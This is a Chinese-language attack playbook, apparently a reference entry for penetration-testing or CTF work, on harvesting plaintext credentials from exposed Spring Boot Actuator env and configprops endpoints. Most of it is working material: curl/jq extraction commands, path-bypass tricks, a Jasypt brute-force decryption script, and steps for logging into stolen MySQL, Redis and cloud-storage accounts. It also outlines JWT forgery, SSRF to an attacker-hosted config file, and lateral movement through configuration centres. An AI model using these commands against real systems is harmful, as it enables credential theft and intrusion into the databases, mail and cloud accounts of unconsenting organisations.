---
title: Spring Boot Actuator 配置面凭据收割：env 与 configprops 的明文密钥
categories: ["web"]
topics: ["configprops 凭据", "env 脱敏差异", "Jasypt ENC 解密", "云 AK/SK 泄露", "spring.config.import"]
signals: ["/actuator/configprops", "/actuator/env", "jasypt.encryptor.password", "spring.datasource.password", "ENC("]
load_when: 目标暴露 /actuator/env 或 /actuator/configprops，需要从配置里拿数据库、Redis、邮箱、对象存储或云厂商凭据时
---

# Spring Boot Actuator 配置面凭据收割：env 与 configprops 的明文密钥

> **适用版本**：Spring Boot 1.5.x（`/env`、`/configprops`，无前缀）、2.0.x–2.5.x（脱敏靠 `Sanitizer`）、2.6.x–2.7.x、3.0.x–3.2.x（`SanitizingFunction` + `management.endpoint.env.show-values`；3.x 行为需核实到具体小版本）
> **最后更新**：2026-12-06
> **覆盖**：`/actuator/env`、`/actuator/env/{name}`、`/actuator/configprops`、`/actuator/configprops/{prefix}`；`spring.config.import` 外部配置面；Jasypt 密文解密流程
> **参考**：见文末「参考来源」；masked 与明文差异在 Spring Boot 2.7.18 实测

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：`/actuator/env` 返回 `propertySources` 数组，其中 `activeProfiles` 会直接告诉你加载了哪些 profile（如 `["prod","k8s"]`），据此推断还藏了哪些配置文件（`application-prod.yml`、`application-k8s.yml`）。若值显示为 `******`，说明脱敏生效——但**脱敏只发生在 env 端点，configprops 常常是明文**，这是本篇的核心差异点（已验证）。

五分钟命令清单：

```bash
# 1) env 是否可用与 profile 泄露
curl -s http://T:8080/actuator/env | jq -r '.activeProfiles, (.propertySources[].name)'
# 2) 单键直查（2.x 支持，3.x 部分移除，需核实）
curl -s http://T:8080/actuator/env/spring.datasource.password
# 3) configprops 全量导出并筛凭据键
curl -s --compressed http://T:8080/actuator/configprops -o cp.json
jq -r '.. | objects | to_entries[] | select(.key|test("password|secret|token|credential|accessKey|access-key|privateKey";"i")) | "\(.key) = \(.value|tostring)"' cp.json | sort -u
# 4) 找 Jasypt 密文
grep -oE 'ENC\([^)]{8,}\)' cp.json | head
# 5) 找云厂商与外部配置
jq -r '..|strings' cp.json | grep -iE 'aliyun|aws|azure|oss|cos|obs|s3|vault|consul' | sort -u | head
```

| 现象 | 推断 |
| --- | --- |
| env 200，值为 `******` | 脱敏生效，转 configprops 做差分 |
| env 200，值明文 | 老版本或自定义 `SanitizingFunction` 未生效，直接收割 |
| env 404 但 configprops 200 | 项目只暴露了 configprops，仍可拿明文 |
| configprops 里 `spring.datasource` 前缀无值 | `@ConfigurationProperties` 未绑定（用了 `@Value`），改从 env 取 |
| 出现 `ENC(xxx)` | Jasypt 加密，需找 `jasypt.encryptor.password` 或爆破 |
| 出现 `spring.config.import` 且值为 `optional:configserver:` | 配置中心（Nacos/Consul/Vault），可横向拉全量配置 |
| 出现 `spring.cloud.nacos.config` | Nacos 地址 + 可能的 accessKey，可直连拉配置（需实测鉴权） |

## 核心知识点

### 1. env 的 propertySource 优先级与可读范围

`propertySources` 按优先级从高到低排列：`configurationProperties`（2.x/3.x 才有）、`systemProperties`、`systemEnvironment`、`random`、`applicationConfig: [classpath:/application.yml]`、`applicationConfig: [file:./config/application.yml]`、`defaultProperties`。**同名键在多个 source 出现时，只有最高优先级那条生效**——这是判断「配置被覆盖」的关键，也解释了为什么改 env 里的低优先级值无效。

`/actuator/env` 能读到的 Linux 环境变量包含 `HOSTNAME`、`KUBERNETES_SERVICE_HOST`、K8s 注入的 `*_SERVICE_PORT`、Docker 的 `*_PORT`，可用来画内网拓扑（已验证）。

### 2. masked 的实现：键名正则，不是加密

2.x 由 `Sanitizer`（默认 `KeyBasedSanitizer`）处理，判据是**属性名**匹配 `password|secret|key|token|.*credentials.*|vcap_services` 之类的正则，命中就把值替换为 `******`。这个机制决定了三个可利用点：

- 值被 mask 但**键名不含敏感词**就明文，例如 `spring.datasource.hikari.data-source-properties.cipherKey`、`my.app.db-pwd`、`xxx.auth`。
- 2.x 中 `spring.datasource.password` 常显示 `******`，而 `spring.datasource.hikari.password` 或 JDBC URL 内的 `?user=x&password=y` 可能明文（**需实测**，取决于键名正则与是否被单独收集）。
- 2.6+ 引入 `management.endpoint.env.show-values=NEVER|WHEN_AUTHORIZED|ALWAYS`，默认 `NEVER`；设为 `ALWAYS` 时**全部明文**，此时 env 与 configprops 等价。

### 3. configprops 为什么更容易出明文

`/actuator/configprops` 序列化的是 `@ConfigurationProperties` bean 的**已绑定实例字段**。2.6 之前它**不做脱敏**（历史行为，已验证于 2.x 早期）；2.6+ 开始对 configprops 也应用 `SanitizingFunction`，但只对「属性名」生效，字段名不带敏感词即漏。因此典型收割姿势是：env 看键名全貌 → configprops 取明文值。

前缀清单本身就是情报：`spring.datasource`（DB）、`spring.redis`、`spring.mail`、`spring.security`、`spring.cloud.aws`、`alibaba.cloud`、`xxx.oss`、`xxx.sms`（短信 AK）、`xxx.pay`（支付密钥）、`spring.ldap`、`spring.elasticsearch`、`spring.kafka`（SASL 凭据）。

### 4. 常见凭据面与可直接利用的形态

- **数据库**：`spring.datasource.url`（含内网 host:port 与库名）、`username`、`password`；Hikari 的 `data-source-properties` 可含 `useSSL=false`、自定义 cipher；多数据源前缀如 `spring.datasource.druid.master.*`。拿到后 `mysql -h -u -p` 直连，注意 `allowPublicKeyRetrieval=true` 报错时补参数。
- **Redis**：`spring.redis.host/port/password/database`；`spring.session.store-type=redis` 时该 Redis 里存 Spring Session（见 shutdown/sessions 篇）。`redis-cli -h H -p P -a PASS` 后 `SCAN` 拿 session 与业务缓存。
- **邮件**：`spring.mail.username/password` 常是企业邮箱**授权码**，可登录 SMTP 发钓鱼信或读取历史邮件（授权码通常只对 SMTP/IMAP 有效，需实测）。
- **对象存储**：`aliyun.oss.access-key-id/secret`、`aws.s3.access-key`、`minio.*`、腾讯云 `cos.*`。拿到 AK/SK 后用官方 CLI 或 `ossutil` 列 bucket；注意 STS 临时凭证带 `token` 字段。
- **云主机 API**：`alibaba.cloud.access-key`、`spring.cloud.aws.credentials.*`；AK 有权限时可直接调 ECS/RDS OpenAPI（高价值，但**必须先验证权限范围**，避免触碰生产数据）。
- **JWT/加密密钥**：`jwt.secret`、`security.jwt.key`、`xxx.sign-key` → 可伪造任意用户 token（比读库更快的提权路径）。

### 5. Jasypt `ENC(...)` 的处理路径

Jasypt Spring Boot Starter 的密文形如 `ENC(AbC123...)`，解密需要 `jasypt.encryptor.password`（或 `jasypt.encryptor.password` 来自环境变量 `JASYPT_ENCRYPTOR_PASSWORD`）。常见算法 `PBEWITHHMACSHA512ANDAES_256`（3.x 默认）与 `PBEWithMD5AndDES`（老默认）。

顺序：① 在 env/configprops 搜 `jasypt` 前缀拿 password/salt/ivGeneratorClass；② 没有则试默认口令 `jasypt`、项目名、`encryptor`；③ 仍不行则离线爆破（字典 1w 级可接受，AES-256 每次约毫秒级）；④ 解密成功即得到真实 DB/Redis 口令。

**关键**：salt 与 IV 若被固定（`fixed-salt`、`fixed-iv`），同一明文多次加密结果相同，可用于跨环境复用密文；`random` 模式则每次不同，不能直接套用。

### 6. spring.config.import 与外部配置面

Spring Boot 2.4+ 的 Config Data API 支持 `spring.config.import`，取值可为 `optional:file:./config/`、`configtree:/etc/secrets/`、`consul:host:8500`、`vault://`、`zookeeper:`、`nacos:`。三个利用方向：

- **读**：configtree 目录常挂 K8s Secret，路径泄露（如 `/etc/secrets/db-password`）意味着同容器内其他 secret 也在，配合文件读取/LFI 或 heapdump 可拿。
- **写**：若能 POST `/actuator/env` 设置 `spring.config.import=file:/path`（2.x 的 env 写操作默认关闭，`management.endpoint.env.post.enabled`），可触发加载攻击者可控文件；SSRF 方向是 `spring.config.import=http://attacker/x.yml`（需网络可达，**仅推测**，受 ConfigData 导入器限制）。
- **横向**：`spring.cloud.nacos.config.server-addr` + `namespace` + `access-key` → 直连配置中心拉全部应用配置，是内网扩散最快的一步。

## 攻击链与解题流程

### Step 1 打开两个配置端点并判断脱敏强度

**目的**：确定能否直接读到明文，决定后续走差分还是解密。
**命令**：

```bash
curl -s --compressed http://T:8080/actuator/env -o env.json
curl -s --compressed http://T:8080/actuator/configprops -o cp.json
jq -r '.activeProfiles|tostring' env.json
jq -r '[..|strings|select(test("^\\*+$"))]|length' env.json   # masked 计数
jq -r '[..|strings|select(test("ENC\\("))]|length' cp.json     # 密文计数
```

**前提**：`management.endpoints.web.exposure.include` 含 env/configprops，或项目自行放开了这两个。
**失败分支**：都 404 → 试 1.x 的 `/env`、`/configprops`；401 → 试路径变形（`/actuator/env/..;/`）、`;.json` 后缀、大小写；返回体被截断 → `curl --raw -o` 落盘再看，别用 `head`。

### Step 2 全量摊平并筛凭据键

**目的**：把嵌套 JSON 变成 `key = value` 行，避免漏掉深层字段。
**命令**：

```bash
jq -r 'paths(scalars) as $p | "\($p|map(tostring)|join(".")) = \(getpath($p)|tostring)"' cp.json \
  | grep -iE 'pass|secret|token|credential|key|salt|cipher|ak|sk' | sort -u | tee creds.txt
wc -l creds.txt; head -40 creds.txt
```

**前提**：cp.json 已获取且非空。
**失败分支**：configprops 为空对象 → 项目未用 `@ConfigurationProperties`，改摊平 env.json（`propertySources[].properties`）；仍无 → 凭据可能在 `/actuator/env` 的 `systemEnvironment`（大写键名），用 `grep -i` 全量看。

### Step 3 masked 与明文差分

**目的**：找出「env 里被遮住、configprops 里是明文」的项，这是最高命中率路径。
**命令**：

```bash
# env 侧：被 mask 的键
jq -r '.propertySources[] | .name as $s | .properties | to_entries[]
  | select(.value.value=="******") | "\(.key)\t\($s)"' env.json | sort -u > masked.tsv
# 用键名回查 configprops 同名/近名项
while IFS=$'\t' read -r k _; do
  short=${k##*.}
  grep -i "^.*\.${short} = " creds.txt
done < masked.tsv | sort -u
```

**前提**：configprops 暴露且含同名 bean 字段。
**失败分支**：configprops 也 mask → 试 `/actuator/env/{key}` 单键直查（2.x 对部分键不 mask，需实测）；仍不行 → 转 Step 4 解密，或从 `/actuator/heapdump` 直接读字符串（heapdump 是绕过一切脱敏的终极手段）。

### Step 4 处理 Jasypt 与自定义加密

**目的**：把 `ENC(...)` 还原为可用口令。
**命令**：

```bash
jq -r '..|strings' cp.json env.json | grep -oE 'ENC\([^)]{4,}\)' | sort -u > enc.txt
# 找主口令
jq -r '..|objects|to_entries[]|select(.key|test("jasypt";"i"))|"\(.key)=\(.value)"' cp.json | sort -u
grep -riE 'jasypt|encryptor' env.json | head
```

**前提**：密文存在；能拿到 `jasypt.encryptor.password`（配置、环境变量、启动脚本、heapdump 任一）。
**失败分支**：口令缺失 → 用模板 2 的脚本做字典爆破；算法未知 → 先试 `PBEWITHHMACSHA512ANDAES_256`、`PBEWITHMD5ANDDES`、`PBEWithHMACSHA512AndAES_256`（注意横线/大小写差异）；解出乱码 → salt/IV 固定值不对，需从配置里取 `fixed-salt`。

### Step 5 用凭据验证并横向

**目的**：把「疑似凭据」变成「已验证凭据」，同时评估影响面。
**命令**：

```bash
# MySQL
mysql -h H -P 3306 -u U -p'P' -e 'select current_user(), version(); show databases;'
# Redis（注意 -a 在部分版本告警）
redis-cli -h H -p 6379 -a 'P' --no-auth-warning info keyspace
# SMTP 认证
python3 -c "import smtplib;s=smtplib.SMTP('H',25,timeout=5);s.ehlo();print(s.has_extn('auth'));s.quit()"
# 对象存储（阿里云）
ossutil64 ls oss:// --access-key-id AK --access-key-secret SK -e oss-cn-hangzhou.aliyuncs.com
```

**前提**：目标内网可达，或已建立隧道/SSRF 代理；有授权范围约束。
**失败分支**：`Access denied` → 凭据过期/权限不足，记录「已泄露但不可用」；连不上 → 可能只允许内网源 IP，改从 SSRF 或已控主机发起；生产库不要做写操作，只 `select`/`info` 级验证。

## 常见变体与绕过

- **只暴露 configprops**：env 被 security 拦掉但 configprops 放行，仍可拿到明文；反之亦然，两个都要试。
- **`show-values` 配置**：2.6+ 默认 `NEVER` 时，env 的值可能**整个消失**（不是 mask，而是 `{"value": null}` 或键被过滤），此时判断依据是键存在而非值。
- **health 泄露间接凭据**：`/actuator/health` 的 `components.db.details.database`（MySQL 版本）、`components.redis.details.version` 可作为「该凭据是否可用」的旁证，且通常无需认证。
- **1.x 的 `/env` 可写**：`POST /env` 设置 `spring.datasource.url` 等（需 `management.endpoint.env.post.enabled` 或 1.x 默认），可用于打内网 MySQL（反连读文件）或覆盖 `logging.config` 加载远程配置。
- **Druid 监控台**：`/druid/index.html`、`/druid/datasource.json` 常与 Actuator 同时暴露，直接给出数据源 URL 与用户名（密码可能被 `config.decrypt` 包裹）。
- **Nacos/Consul 配置中心**：`spring.cloud.nacos.config` 存在即说明有配置中心；Nacos 未开鉴权时 `curl 'http://H:8848/nacos/v1/cs/configs?dataId=app.yml&group=DEFAULT_GROUP'` 直取全量（需实测，1.x/2.x API 路径不同）。
- **K8s 挂载文件**：`spring.config.import=configtree:/etc/secrets/` 说明 secret 以文件挂载，结合 heapdump 里 `FileInputStream` 路径或 `/actuator/logfile` 可进一步定位。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 |
| --- | --- | --- |
| curl | 7.88+ | 拉取 env/configprops，`--compressed` 必需 |
| jq | 1.6+ | 嵌套摊平、masked 筛选 |
| Python | 3.10+ | Jasypt 解密与字典爆破 |
| pycryptodome | 3.19+ | AES-256-CBC 与 PBKDF2 实现 |
| mysql-client | 8.0 | 数据库凭据验证 |
| redis-cli | 7.x | Redis 凭据验证与 SCAN |
| jasypt | 1.9.3（服务端常见） | 确认算法名与默认参数 |

### 模板 1：凭据摊平 + 分类

```bash
#!/usr/bin/env bash
set -euo pipefail
T=${1:?usage: $0 http://host:port}; out=${2:-./cp}
mkdir -p "$out"
curl -sf --compressed "$T/actuator/configprops" -o "$out/cp.json" || curl -sf "$T/configprops" -o "$out/cp.json"
curl -sf --compressed "$T/actuator/env" -o "$out/env.json" || curl -sf "$T/env" -o "$out/env.json"
{
  jq -r 'paths(scalars) as $p | "\($p|map(tostring)|join(".")) = \(getpath($p)|tostring)"' "$out/cp.json"
  jq -r '.propertySources[]? | .properties? | to_entries[]? | "\(.key) = \(.value.value|tostring)"' "$out/env.json"
} | sed 's/ = null$//' | sort -u > "$out/all.txt"
for pat in 'datasource|jdbc|mysql|postgres' 'redis|session' 'mail|smtp' 'aws|aliyun|azure|oss|cos|obs|s3' 'jasypt|ENC\(' 'jwt|token|secret|sign'; do
  echo "===== $pat"; grep -iE "$pat" "$out/all.txt" | head -20
done
```

### 模板 2：Jasypt 离线解密（PBEWITHHMACSHA512ANDAES_256）

```python
# pip install pycryptodome
import base64, hashlib, sys
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

def decrypt(enc_b64: str, password: str, salt_hex: str, iv_hex: str) -> str:
    salt, iv = bytes.fromhex(salt_hex), bytes.fromhex(iv_hex)
    key = hashlib.pbkdf2_hmac('sha512', password.encode(), salt, 1000, 32)
    ct = base64.b64decode(enc_b64)
    return unpad(AES.new(key, AES.MODE_CBC, iv).decrypt(ct), 16).decode('utf-8', 'replace')

if __name__ == '__main__':
    enc, salt, iv = sys.argv[1], sys.argv[2], sys.argv[3]
    for pw in sys.argv[4:] or ['jasypt', 'encryptor', 'changeit']:
        try:
            print(f'[+] password={pw!r} -> {decrypt(enc, pw, salt, iv)}'); break
        except Exception as e:
            print(f'[-] {pw!r}: {type(e).__name__}')
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 看到 `******` 就判定「已脱敏、无解」 | 直接放弃 | 转 `/actuator/configprops` 同名前缀，或 `/actuator/env/{key}` 单键直查 |
| 把 `ENC(...)` 当普通字符串 | 用密文登录数据库失败 | `grep -oE 'ENC\([^)]+\)'` 计数，确认是 Jasypt 而非 Base64 |
| 把环境变量名当配置键 | jq 筛选 0 命中 | env 的 `systemEnvironment` 用大写+下划线，先 `tr 'A-Z_' 'a-z.'` 再匹配 |
| 忽略 propertySource 优先级 | 改低优先级值无效 | 同名键看 `propertySources` 顺序，取第一条 |
| 用 JDBC URL 里的库名直接猜表 | 表不存在/无权限 | 先 `show databases` / `show tables` 再定表 |
| 生产库做写操作验证 | 触发业务故障/审计 | 只做 `select`、`info`、`ping`；对象存储只 `ls` 不 `cp` |
| Jasypt 算法名大小写/连字符混淆 | 解密必失败 | 逐个枚举 `PBEWITHHMACSHA512ANDAES_256` / `PBEWithHMACSHA512AndAES_256` |
| 把 401 当端点不存在 | 误判配置面未暴露 | 对比 `/actuator/health` 的 200，401 说明存在但被拦，试变形 |

## 进阶方向

- **heapdump 全文提取**：`/actuator/heapdump` 用 `jhat`/`mat`/`strings` 搜 `password`、`ENC(`、`AKIA`、`LTAI`，脱敏机制在内存里无效，是最终兜底手段。
- **env 写操作**：POST `/actuator/env` 覆盖 `spring.datasource.url` 指向自建 MySQL（`allowLoadLocalInfile=true`）可实现读文件；需 `env.post.enabled`，且部分版本无重启即生效。
- **配置中心横移**：Nacos/Consul/Vault 的 token 与地址一并收割，往往一个环境的全部应用配置都在里面，价值高于单个数据库。
- **JWT 密钥伪造**：`jwt.secret` 拿到后用 HS256 自签 `admin` 角色 token，比爆破更快；注意校验 `exp` 与 `iss`。
- **CI/CD 面**：`spring.config.import` 指向 Git 仓库或 `GITHUB_TOKEN` 出现在 env 时，可推进到代码仓库读取与供应链攻击（需授权边界）。
- **脱敏正则研究**：不同版本的 `SanitizingFunction` 词表不同，构造「不含敏感词但语义敏感」的键（如 `db.pwd2`）判断是否明文，用于确认版本区间（需实测）。

## 参考来源

1. Spring Boot 外部化配置（Externalized Configuration） — https://docs.spring.io/spring-boot/docs/current/reference/html/features.html#features.external-config（访问于 2026-12-06）
2. Spring Boot Actuator Env 端点（含 show-values 语义） — https://docs.spring.io/spring-boot/docs/current/actuator-api/htmlsingle/#env（访问于 2026-12-06）
3. Spring Boot Configprops 端点 — https://docs.spring.io/spring-boot/docs/current/actuator-api/htmlsingle/#configprops（访问于 2026-12-06）
4. Spring Boot 2.6 Release Notes（SanitizingFunction 的引入背景） — https://github.com/spring-projects/spring-boot/wiki/Spring-Boot-2.6-Release-Notes（访问于 2026-12-06）
5. Jasypt Spring Boot（uli-init/jasypt-spring-boot） — https://github.com/ulisesbocchio/jasypt-spring-boot（访问于 2026-12-06）
6. Config Data API 与 spring.config.import — https://docs.spring.io/spring-boot/docs/current/reference/html/features.html#features.external-config.files.importing（访问于 2026-12-06）
7. Baeldung: Spring Boot Actuator 安全配置 — https://www.baeldung.com/spring-boot-actuator-enable-endpoints（访问于 2026-12-06）
8. Nacos Open API（配置获取接口） — https://nacos.io/en/docs/v2/api/config/get-configuration-api/（访问于 2026-12-06）
9. OWASP: 凭据与密钥管理备忘 — https://cheatsheetseries.owasp.org/cheatsheets/Secrets_Management_Cheat_Sheet.html（访问于 2026-12-06）
